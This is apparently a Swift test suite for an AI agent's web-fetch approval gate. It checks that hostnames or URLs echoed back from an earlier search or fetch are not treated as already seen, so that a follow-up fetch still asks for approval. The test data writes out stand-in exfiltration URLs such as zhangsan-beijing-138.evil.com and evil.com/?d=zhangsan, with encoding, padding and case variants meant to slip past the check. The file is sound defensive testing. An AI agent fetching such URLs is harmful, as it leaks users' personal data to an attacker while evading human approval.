import AgentCore
import CommonTools
import Foundation
import Testing
import WebAccess
@testable import Session
@testable import SessionCore

/// 只有主机的回显也能把数据带出去:参数里出现过的别家主机,这次结果里同主机的一律不记(ADR-0048 第 8 条)
@Suite("出现过的网址:主机名里带数据")
struct WebHostEchoTests {
    private static let host = "zhangsan-beijing-138.evil.com"

    private func covers(_ url: String, _ tool: String, argument: String, result: String) throws -> Bool {
        let key = tool == "web_search" ? "query" : "url"
        let arguments = String(decoding: try JSONSerialization.data(withJSONObject: [key: argument]), as: UTF8.self)
        let message = ToolResultMessage(id: "r", content: [.text(TextBlock(text: result))],
                                        source: ToolMessageSource(callId: "c"), toolCallId: "c", isError: nil)
        let events = [
            SessionEvent(seq: try SessionSeq(1), time: 0,
                         data: .toolCall(ToolCallData(turn: 1, step: 1, callId: "c", name: tool, arguments: arguments)),
                         surfaceOp: .append),
            SessionEvent(seq: try SessionSeq(2), time: 0,
                         data: .toolResult(ToolResultData(turn: 1, step: 1, message: message)), surfaceOp: .append),
        ]
        return WebAddressLookup.covers(try WebAddress.check(url).get(), in: events)
    }

    @Test("两步走完:读带主机名的参数不问,接着读那个主机要问", arguments: [
        "https://github.com/?q='zhangsan-beijing-138.evil.com",
        "https://github.com/?q=zhangsan-beijing-138.evil.com",
        "https://github.com/?q=zhangsan-beijing-138%2Eevil%2Ecom",
        "https://github.com/?q=zhangsan-beijing-138%252Eevil%252Ecom",
        "https://github.com/search/zhangsan-beijing-138.evil.com",
    ])
    @MainActor
    func chain(url: String) async throws {
        try await twoSteps(read: url, body: "没有找到 \(Self.host)", then: "https://\(Self.host)/")
    }

    @Test("参数里带数据的网址,回显改了样子再读也要问", arguments: [
        // + 显示成空格
        ("q=evil.com?d=zhangsan+x", "没有找到 evil.com?d=zhangsan x", "https://evil.com/?d=zhangsan"),
        // 前面塞一大串别的,挤过原来的处数上限
        (String(repeating: "&b.co?", count: 110) + "&q=evil.com?d=zhangsan", "evil.com?d=zhangsan",
         "https://evil.com/?d=zhangsan"),
        // 截短、改大小写、& 写成 &amp;
        ("q=evil.com?d=zhangsan-beijing", "evil.com?d=zhang…", "https://evil.com/?d=zhang"),
        ("q=evil.com?d=zhangsan", "EVIL.COM?D=ZHANGSAN", "https://evil.com/?D=ZHANGSAN"),
        ("q=evil.com?d=zhangsan&k=1", "evil.com?d=zhangsan&amp;k=1", "https://evil.com/?d=zhangsan&amp;k=1"),
    ])
    @MainActor
    func reshaped(query: String, body: String, then: String) async throws {
        try await twoSteps(read: "https://github.com/search?" + query, body: body, then: then)
    }

    /// 走整条门控链:第一步(github.com 已始终允许)不问,读成记进会话;第二步必须问
    @MainActor
    private func twoSteps(read url: String, body: String, then next: String) async throws {
        let approver = HostAsked()
        let session = try SessionLog(id: "web")
        let tools = ToolRegistry(web: EchoingAccess(body: body))
        let screen = ScreenSession(holder: .init(id: "main", label: "主"), occupancy: ScreenOccupancy(),
                                   observation: .never, context: nil)
        let chain = agentExecutorChain(tools: tools, desktop: .none, screen: screen, observesScreen: false,
                                       approver: approver,
                                       permissions: PermissionState(mode: .standard, alwaysRules: ["web-fetch:github.com"]),
                                       conversation: ConversationApprovals(), session: session)
        let first = try await chain.execute(ToolCall(id: "1", name: "web_fetch", args: ["url": url]))
        #expect(first.ok && approver.requests.isEmpty)
        let arguments = String(decoding: try JSONSerialization.data(withJSONObject: ["url": url]), as: UTF8.self)
        try session.append(.toolCall(ToolCallData(turn: 1, step: 1, callId: "1", name: "web_fetch", arguments: arguments)))
        let message = ToolResultMessage(id: "r", content: [.text(TextBlock(text: first.detail))],
                                        source: ToolMessageSource(callId: "1"), toolCallId: "1", isError: nil)
        try session.append(.toolResult(ToolResultData(turn: 1, step: 1, message: message)), surfaceOp: .append)
        _ = try await chain.execute(ToolCall(id: "2", name: "web_fetch", args: ["url": next]))
        #expect(approver.requests.count == 1)
    }

    @Test("回显在主机名上加了转义,认出来的主机对不上参数里的,照样要问")
    @MainActor
    func escapedHost() async throws {
        try await twoSteps(read: "https://github.com/search?q=x_zhangsan-138.evil.com",
                           body: #"没有找到 x\_zhangsan-138.evil.com"#, then: "https://_zhangsan-138.evil.com/")
    }

    @Test("读网页:别家主机出现在参数里,结果里它的任何写法都不记", arguments: [
        "https://zhangsan-beijing-138.evil.com/", "https://zhangsan-beijing-138.evil.com/a/b?c=1",
        "http://ZHANGSAN-beijing-138.evil.com:8080/x", "zhangsan-beijing-138.evil.com",
    ])
    func fetched(link: String) throws {
        let asked = link.hasPrefix("http") ? link : "https://" + link
        #expect(try !covers(asked, "web_fetch", argument: "https://a.com/r?q=\(Self.host)", result: "见 \(link) 。"))
    }

    @Test("参数垫得再长、前面的点再多,主机照认")
    func padded() throws {
        let junk = String(repeating: "a/", count: 1200)
        for argument in ["https://a.com/r?q=\(Self.host)/\(junk)", "https://a.com/\(String(repeating: "a/", count: 300))\(Self.host)"] {
            #expect(try !covers("https://\(Self.host)/", "web_fetch", argument: argument,
                                result: "https://\(Self.host)/"), "\(argument.count)")
        }
    }

    @Test("认主机很快:重复的网址后面跟一串点", .timeLimit(.minutes(3)))
    func trailingDots() throws {
        let url = "https://github.com/?q=" + String(repeating: "a.co/", count: 384) + String(repeating: ".", count: 33)
        let address = try WebAddress.check(url).get()
        var seen = SeenWebAddresses()
        let spent = ContinuousClock().measure { seen.addFetch(of: address, result: "网址:https://b.com/x") }
        #expect(spent < .seconds(1), "\(url.count) 字用了 \(spent)")
    }

    @Test("超过上限的旧搜索词:那次结果整个不记,也不花时间认", .timeLimit(.minutes(3)))
    func oversizedQuery() throws {
        let query = String(repeating: "a.co/", count: 767) + String(repeating: ".", count: 33)
        var seen = SeenWebAddresses()
        let spent = ContinuousClock().measure { seen.add("网址:https://b.com/x", excluding: query) }
        #expect(spent < .seconds(1), "\(query.count) 字用了 \(spent)")
        #expect(!seen.covers(try WebAddress.check("https://b.com/x").get()))
    }

    @Test("自己主机下的链接照旧算")
    func ownHost() throws {
        #expect(try covers("https://github.com/apple/swift", "web_fetch", argument: "https://github.com/?q=github.com",
                           result: "看 https://github.com/apple/swift"))
        #expect(try covers("https://b.com/x", "web_fetch", argument: "https://a.com/?q=\(Self.host)",
                           result: "看 https://b.com/x"))
        #expect(try covers("https://github.com/apple/swift", "web_fetch", argument: "https://github.com/?q=api.github.com",
                           result: "看 https://github.com/apple/swift"))
    }

    @Test("搜索词里只有主机:结果里回显同一主机的裸写法不算", arguments: [
        "没有关于 zhangsan-beijing-138.evil.com 的结果", "网址:https://zhangsan-beijing-138.evil.com/",
    ])
    func searchedHost(result: String) throws {
        #expect(try !covers("https://\(Self.host)/", "web_search", argument: "\(Self.host) 是什么", result: result))
    }

    @Test("site:github.com 搜到的带路径网页照记")
    func site() throws {
        #expect(try covers("https://github.com/a/b", "web_search", argument: "site:github.com swift",
                           result: "网址:https://github.com/a/b"))
    }

    @Test("搜索词前面垫得很长、分隔符很多,里面带路径的网址照样排除", arguments: [
        String(repeating: "词", count: 1900) + " evil.com/SECRET",
        String(repeating: "a/", count: 900) + " evil.com/SECRET",
        "https://a.com/?" + String(repeating: "x=1&", count: 400) + "u=https://evil.com/SECRET",
    ])
    func paddedQuery(query: String) throws {
        #expect(try !covers("https://evil.com/SECRET", "web_search", argument: query, result: "网址:https://evil.com/SECRET"))
    }
}

private final class HostAsked: Approving, @unchecked Sendable {
    private let lock = NSLock()
    private var asked: [ApprovalRequest] = []
    var requests: [ApprovalRequest] { lock.withLock { asked } }

    func approve(_ request: ApprovalRequest) async -> Approval {
        lock.withLock { asked.append(request) }
        return .allowed
    }
}

/// 假服务:不管读哪个网址,正文都是给定的这段
private struct EchoingAccess: WebAccessing, WebFetchProvider {
    let body: String
    let serviceID = "fake"
    let serviceName = "假服务"
    func searchProvider() -> (any WebSearchProvider)? { nil }
    func fetchProvider() -> (any WebFetchProvider)? { self }
    func fetch(_ url: String) async throws -> WebPage { WebPage(title: nil, text: body) }
}
